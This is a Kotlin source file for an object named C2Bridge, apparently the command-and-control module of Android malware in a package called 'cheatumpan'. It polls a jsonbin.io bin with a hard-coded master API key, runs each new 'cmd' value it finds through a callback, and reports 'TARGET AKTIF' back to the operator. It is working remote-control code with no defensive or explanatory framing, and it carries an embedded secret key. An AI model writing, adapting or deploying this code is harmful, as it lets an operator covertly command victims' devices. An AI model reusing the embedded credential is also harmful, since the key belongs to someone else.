package com.vero.cheatumpan

import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

object C2Bridge {
    private const val BIN_ID = "6b24a6e71b791d55a1fbf9f6"
    private const val API_KEY = "\$2a\$10\$NRMF1L4/BtIcRn7Cfvf3xuGGn.dThmXTVJUoRjBTKx5qJzqh8LThy"
    private var lastCmd = ""

    fun start(isRunning: () -> Boolean, onCommand: (String) -> Unit) {
        while (isRunning()) {
            try {
                val url = URL("https://api.jsonbin.io/v3/b/$BIN_ID/latest")
                val conn = url.openConnection() as HttpURLConnection
                conn.setRequestProperty("X-Master-Key", API_KEY)
                conn.connectTimeout = 10000
                val resp = conn.inputStream.bufferedReader().readText()
                val record = JSONObject(resp).getJSONObject("record")
                val inner = if (record.has("record")) record.getJSONObject("record") else record
                val cmd = inner.optString("cmd", "idle")
                if (cmd.isNotEmpty() && cmd != lastCmd && cmd != "idle") {
                    lastCmd = cmd
                    onCommand(cmd.lowercase())
                    sendStatus("TARGET AKTIF")
                }
            } catch (_: Exception) {}
            Thread.sleep(2000)
        }
    }

    fun sendStatus(status: String) {
        Thread {
            try {
                val url = URL("https://api.jsonbin.io/v3/b/$BIN_ID")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "PUT"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("X-Master-Key", API_KEY)
                val body = JSONObject()
                    .put("status", status)
                    .put("cmd", "idle")
                    .toString()
                conn.outputStream.write(body.toByteArray())
                conn.inputStream.close()
            } catch (_: Exception) {}
        }.start()
    }
}
